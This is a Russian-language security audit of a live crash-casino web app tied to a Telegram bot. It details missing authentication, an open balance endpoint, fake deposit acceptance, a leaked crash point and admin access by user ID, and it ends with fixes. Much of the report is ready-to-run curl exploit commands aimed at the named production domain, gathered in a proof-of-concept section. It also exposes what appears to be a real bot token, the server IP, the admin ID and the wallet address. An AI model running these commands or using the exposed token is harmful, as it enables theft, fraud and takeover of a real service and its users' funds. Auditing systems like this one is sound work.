# 🔒 АУДИТ БЕЗОПАСНОСТИ — Рокетка Казино (ПРОДАКШЕН)

**Цель:** https://autorunok59.ru/rocket/  
**Дата:** Январь 2026  
**Версия бэкенда:** /opt/roketka/backend/app.py (2117 строк)  
**Версия фронтенда:** Продакшен бандл index-BHnCzKTq.js (19 января 2026)  
**Инфра:** Ubuntu, Caddy 2.10.2, Uvicorn (порт 8002), SQLite  

---

## РЕЗЮМЕ

| Уровень | Количество |
|---------|-----------|
| 🔴 КРИТИЧЕСКИЕ | 8 |
| 🟠 ВЫСОКИЕ | 6 |
| 🟡 СРЕДНИЕ | 5 |
| 🔵 НИЗКИЕ | 3 |

**Общий вердикт: СИСТЕМА ПОЛНОСТЬЮ СКОМПРОМЕТИРОВАНА.**  
Любой пользователь может получить неограниченный баланс, украсть средства других пользователей, предсказать исход игры и получить доступ к админ-панели.

---

## 🔴 КРИТИЧЕСКИЕ УЯЗВИМОСТИ

### CRIT-1: Отсутствие аутентификации — вся система без защиты

**Расположение:** Все эндпоинты бэкенда  
**CVSS:** 10.0  

Вся система авторизации строится на передаче `telegram_id` как query-параметра или в теле запроса. **Нет токенов, сессий, JWT, cookies — ничего.** Любой человек может действовать от имени любого пользователя, зная (или перебирая) его telegram_id.

```
GET /api/user/415254917
POST /api/bet?telegram_id=415254917  {"amount": 100}
POST /api/withdraw  {"telegram_id": 415254917, ...}
GET /api/admin/stats?telegram_id=415254917  ← доступ к админке
```

**Фронтенд (продакшен)** подтверждает — все запросы передают `telegram_id` в открытом виде:
```js
fetch(`${aa}/api/bet?telegram_id=${n}`, { method: "POST", ... })
fetch(`${Vi}/admin/stats?telegram_id=${n.telegram_id}`)
fetch(`${Vi}/admin/withdrawal/${L}/approve?telegram_id=${n.telegram_id}`, { method: "POST" })
```

**Импакт:** Полный захват любого аккаунта. Доступ к админ-панели. Вывод средств от имени жертвы.

---

### CRIT-2: Открытый эндпоинт пополнения баланса

**Расположение:** `POST /api/user/{telegram_id}/add-balance`  
**CVSS:** 10.0

```python
@app.post("/api/user/{telegram_id}/add-balance")
def add_balance(telegram_id: int, amount: float = Body(..., embed=True)):
    user.balance += amount  # Без проверки, без лимитов
```

**Нет никакой проверки прав!** Любой пользователь может пополнить баланс любого аккаунта на произвольную сумму:

```bash
curl -X POST https://autorunok59.ru/rocket/api/user/ЛЮБОЙ_ID/add-balance \
  -H "Content-Type: application/json" \
  -d '{"amount": 999999999}'
```

**Импакт:** Бесконечные деньги. Полное обесценивание экономики.

---

### CRIT-3: Манипуляция депозитами — фальсификация TON транзакций

**Расположение:** `POST /api/deposit/manual`  
**CVSS:** 9.8

Эндпоинт зачисляет депозит **без проверки реальности транзакции в блокчейне:**

```python
@app.post("/api/deposit/manual")
def manual_deposit(request: DepositRequest):
    # Единственная проверка — не использован ли уже tx_hash
    existing = session.exec(select(Deposit).where(Deposit.tx_hash == request.tx_hash)).first()
    # Нет проверки через TON API!
    amount_rub = request.amount_ton * TON_TO_RUB  # Доверяем amount из запроса!
    user.balance += amount_rub
```

Атакующий может:
```bash
curl -X POST https://autorunok59.ru/rocket/api/deposit/manual \
  -H "Content-Type: application/json" \
  -d '{"telegram_id": 12345, "tx_hash": "fake_tx_любой_уникальный_хеш", "amount_ton": 1000}'
```

Результат: +500,000 Ⓜ на баланс без реального перевода.

**Импакт:** Бесконечное пополнение баланса фальшивыми транзакциями.

---

### CRIT-4: Утечка crash_point через API — предсказание исхода игры

**Расположение:** `GET /api/rounds/state` (строка 1671 бэкенда)  
**CVSS:** 9.5

```python
state = {
    "next_crash_point": crash_pt if status == "waiting" else None,
    # ☝ crash_point передаётся клиенту ВО ВРЕМЯ ФАЗЫ СТАВОК!
}
```

Продакшен фронтенд получает это значение:
```js
if (typeof Xe.next_crash_point == "number" && Ve(Xe.next_crash_point), ft === "waiting") {
```

И отображает его (только в admin mode), но **API отдаёт его ВСЕМ без проверки**:

```bash
curl https://autorunok59.ru/rocket/api/rounds/state
# Ответ содержит: "next_crash_point": 2.45
# Теперь игрок знает, что краш будет на x2.45, и может кешаутить перед крашом
```

**Импакт:** 100% предсказуемость каждого раунда. Гарантированный выигрыш.

---

### CRIT-5: IDOR на всех пользовательских эндпоинтах

**Расположение:** Все GET/POST с telegram_id  
**CVSS:** 9.0

Нет проверки принадлежности ресурса текущему пользователю:

- `GET /api/user/{id}` — чтение данных (баланс, статистика) любого пользователя
- `GET /api/deposits/{id}` — чтение истории депозитов любого пользователя
- `GET /api/withdraw/{id}` — чтение заявок на вывод любого пользователя
- `POST /api/withdraw` — создание заявки от имени любого пользователя
- `POST /api/bet?telegram_id=X` — ставка от имени любого пользователя

**Импакт:** Полный доступ к данным и действиям от имени жертвы.

---

### CRIT-6: Админ-панель защищена только telegram_id

**Расположение:** Бэкенд строки 1689-1694, фронтенд строка 27415  
**CVSS:** 9.0

**Бэкенд:**
```python
ADMIN_TELEGRAM_IDS = [415254917]

def check_admin(telegram_id: int):
    if telegram_id not in ADMIN_TELEGRAM_IDS:
        raise HTTPException(status_code=403, detail="Доступ запрещён")
```

**Фронтенд (продакшен):**
```js
H1 = 415254917,
// Админ-панель доступна если f?.telegram_id === H1
```

Для доступа к админке достаточно передать `telegram_id=415254917` в запросе:
```bash
curl "https://autorunok59.ru/rocket/api/admin/stats?telegram_id=415254917"
curl "https://autorunok59.ru/rocket/api/admin/users?telegram_id=415254917&limit=100"
curl -X POST "https://autorunok59.ru/rocket/api/admin/user/ЖЕРТВА/balance?telegram_id=415254917" \
  -d '{"amount": -99999}'
curl -X POST "https://autorunok59.ru/rocket/api/admin/withdrawal/1/approve?telegram_id=415254917"
```

**Импакт:** Полный контроль над платформой. Изменение балансов. Одобрение/отклонение выводов.

---

### CRIT-7: Захардкоженный BOT_TOKEN

**Расположение:** app.py строка 54  
**CVSS:** 8.5

```python
BOT_TOKEN = "8512563352:AAF2kpCfPnXf705r_8zwYFYwnSSDJlWw6E4"
```

Токен бота `@avtorunokperm_bot` зашит прямо в исходный код. Это позволяет:
- Отправлять сообщения всем пользователям от имени бота
- Получать информацию о всех чатах бота
- Создавать Telegram Stars инвойсы от имени бота
- Полный контроль над ботом

---

### CRIT-8: Непроверенный Telegram Stars webhook

**Расположение:** `POST /api/stars/webhook`  
**CVSS:** 8.5

Webhook для обработки оплаты Stars не проверяет подпись Telegram. Атакующий может отправить поддельный webhook и зачислить баланс без реальной оплаты.

---

## 🟠 ВЫСОКИЕ УЯЗВИМОСТИ

### HIGH-1: CORS allow_origins=["*"]

**Расположение:** app.py строка 240-244  

```python
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)
```

Любой сайт может делать запросы к API. В сочетании с отсутствием аутентификации — любой вредоносный сайт может выполнять действия от имени пользователя.

---

### HIGH-2: Предсказуемый ГСЧ (генератор случайных чисел)

**Расположение:** app.py строка 220-233

```python
def generate_crash_point() -> float:
    h = random.getrandbits(52)  # random модуль Python — Mersenne Twister
    if h % 33 == 0:
        return 1.00
    result = (100 * e - h) / (e - h)
    crash = max(1.00, result / 100)
    return round(min(crash, 100.0), 2)
```

Используется `random.getrandbits()` — это Mersenne Twister, **криптографически НЕ стойкий**. После наблюдения ~624 значений (через утечку CRIT-4) атакующий может полностью предсказать все будущие crash_point, даже без прямой утечки.

---

### HIGH-3: Гонка состояний (Race Conditions) на ставках и кешауте

**Расположение:** Все финансовые операции  

SQLite без правильной блокировки. Множественные одновременные запросы могут:
- Двойное списание ставки
- Двойной кешаут одной ставки
- Пополнение и вывод одновременно → отрицательный баланс

---

### HIGH-4: Отсутствие Rate Limiting

Нигде в системе нет ограничения скорости запросов. Атакующий может:
- Перебирать все telegram_id для сбора данных пользователей
- Спамить ставками
- DDoS-атака через массовые запросы к API

---

### HIGH-5: Фейковые игроки — обман пользователей

**Расположение:** Продакшен фронтенд, строки ~27410-27500

Фронтенд генерирует **фальшивых игроков** с русскими и английскими именами, фальшивыми ставками и кешаутами. Списки включают 120+ имён (L5, z1, U5, D5, z5, GC):

```js
L5 = ["Алексей 🚀", "Мария ✨", "Дима 💎", "Настя 🌙", ...]
z1 = ["x100_grind🎰", "bet_machine💰", "non_stop🔥", ...]  // "грайндеры"
U5 = ["ночной_волк🐺", "night_owl🦉", ...]  // "ночные"
z5 = ["CryptoKing👑", "whale_alert🐋", ...]  // "киты"
```

Фейки выбираются по времени суток: ночью — "ночные", днём — "дневные", рандомные суммы 50-50000 Ⓜ. Пользователь видит оживлённое казино, хотя реальных игроков может быть 0.

**Это обмуление (fraud) — создание ложного впечатления о популярности для привлечения реальных ставок.**

---

### HIGH-6: Кошелёк для депозитов в открытом коде

**Расположение:** Бэкенд строка 50, фронтенд строка 25586

```python
DEPOSIT_WALLET = "UQBTDTjTTuI6g70NrIE97cpTMKVyS_HhFY4BiFL-KeXzfu4K"
```

```js
BC = "UQBTDTjTTuI6g70NrIE97cpTMKVyS_HhFY4BiFL-KeXzfu4K"
```

Адрес кошелька зашит в обоих местах. Потенциальные фишинговые атаки с подменой адреса, если атакующий получит доступ к серверу.

---

## 🟡 СРЕДНИЕ УЯЗВИМОСТИ

### MED-1: SQLite в продакшене

SQLite не поддерживает параллельные записи, не масштабируется, нет резервного копирования. Один файл `rocket.db` — единственная точка хранения данных.

### MED-2: Отсутствие валидации сумм

Нет проверки на отрицательные суммы ставок, депозитов, выводов. Атакующий может передать отрицательную сумму и получить деньги вместо списания.

### MED-3: Sensitive data в логах

```python
print(f"[DEPOSIT] Received: telegram_id={request.telegram_id}, tx_hash={request.tx_hash[:20]}..., amount={request.amount_ton} TON")
```

Финансовые данные пишутся в stdout без фильтрации.

### MED-4: Telegram Login Widget без серверной проверки

Фронтенд использует Telegram Login Widget (`avtorunokperm_bot`), но бэкенд (`/api/telegram-login`) не проверяет HMAC-подпись данных от Telegram. Атакующий может подделать авторизацию.

### MED-5: Нет HTTPS enforcement в приложении

Приложение полагается на Caddy для HTTPS, но WebSocket URL в фронтенде строится как `ws://` (не `wss://`):
```js
const Ke = `ws://${window.location.host}/ws/rounds`;
```

---

## 🔵 НИЗКИЕ УЯЗВИМОСТИ

### LOW-1: Нет Content Security Policy

Caddy не отправляет CSP, X-Frame-Options, X-Content-Type-Options и другие заголовки безопасности. Возможны XSS и clickjacking атаки.

### LOW-2: Admin ID захардкожен в фронтенде

```js
H1 = 415254917
```

Telegram ID администратора виден в публичном JavaScript. Упрощает целенаправленные атаки на аккаунт владельца.

### LOW-3: Debug-логи в продакшене

```python
print(f"[FLYING START] game_id={game.id} current_crash_point={self.current_crash_point}")
```

Crash_point пишется в логи, которые могут быть доступны через systemd journal.

---

## НОВЫЕ ФИЧИ В ПРОДАКШЕНЕ (vs. старая версия)

Сравнение продакшен бандла (19 января) с исходниками (13 января):

| Фича | Старая | Продакшен |
|------|--------|-----------|
| Telegram Login Widget | ❌ | ✅ (через @avtorunokperm_bot) |
| Фейковые игроки | Базовая версия | Расширенная (120+ имён, по времени суток) |
| Уровневая система | ✅ | ✅ (без изменений) |
| Админ-панель | ✅ | ✅ + показ next_crash_point |
| localStorage для юзера | ❌ | ✅ (roketka_user) |
| Кнопка Logout | ❌ | ✅ |
| Имя бота | Неизвестно | avtorunokperm_bot |

---

## ДЕМОНСТРАЦИЯ АТАКИ (Proof of Concept)

### 1. Получить баланс любого пользователя:
```bash
curl https://autorunok59.ru/rocket/api/user/415254917
```

### 2. Пополнить свой баланс на 1 000 000:
```bash
curl -X POST https://autorunok59.ru/rocket/api/user/СВОЙ_ID/add-balance \
  -H "Content-Type: application/json" -d '{"amount": 1000000}'
```

### 3. Узнать crash_point до начала раунда:
```bash
curl https://autorunok59.ru/rocket/api/rounds/state | jq .next_crash_point
```

### 4. Получить админ-доступ:
```bash
curl "https://autorunok59.ru/rocket/api/admin/users?telegram_id=415254917&limit=1000"
```

### 5. Фальшивый депозит (без реального перевода TON):
```bash
curl -X POST https://autorunok59.ru/rocket/api/deposit/manual \
  -H "Content-Type: application/json" \
  -d '{"telegram_id": СВОЙ_ID, "tx_hash": "fake_'$(date +%s)'", "amount_ton": 100}'
```

---

## РЕКОМЕНДАЦИИ (приоритет)

1. **[НЕМЕДЛЕННО]** Добавить JWT/session-based аутентификацию. Использовать Telegram `initData` с HMAC-валидацией на сервере.
2. **[НЕМЕДЛЕННО]** Удалить или защитить эндпоинт `add-balance` (только для офлайн-тестов).
3. **[НЕМЕДЛЕННО]** Убрать `next_crash_point` из ответа `rounds/state`.
4. **[НЕМЕДЛЕННО]** Проверять TON транзакции через блокчейн API перед зачислением.
5. **[НЕМЕДЛЕННО]** Перенести BOT_TOKEN в переменные окружения.
6. **[НЕМЕДЛЕННО]** Проверять HMAC-подпись Telegram Stars webhook.
7. **[КРИТИЧНО]** Заменить `random` на `secrets` или аппаратный ГСЧ.
8. **[КРИТИЧНО]** Добавить RBAC для админ-эндпоинтов.
9. **[ВЫСОКИЙ]** Ограничить CORS конкретными доменами.
10. **[ВЫСОКИЙ]** Добавить rate limiting (например, fastapi-limiter).
11. **[СРЕДНИЙ]** Мигрировать с SQLite на PostgreSQL.
12. **[СРЕДНИЙ]** Добавить заголовки безопасности (CSP, X-Frame-Options, etc.).
13. **[НИЖНИЙ]** Убрать debug-логи с чувствительными данными.

---

## ИНФОРМАЦИЯ ДЛЯ СПРАВКИ

- **Сервер:** 5.129.199.115
- **Домен:** autorunok59.ru
- **Бот:** @avtorunokperm_bot
- **Admin Telegram ID:** 415254917
- **Кошелёк:** UQBTDTjTTuI6g70NrIE97cpTMKVyS_HhFY4BiFL-KeXzfu4K
- **PM2 процессы:** dps-bot, dps-chat, dps-server, userbot-1, userbot-2
- **Systemd:** roketka-backend.service
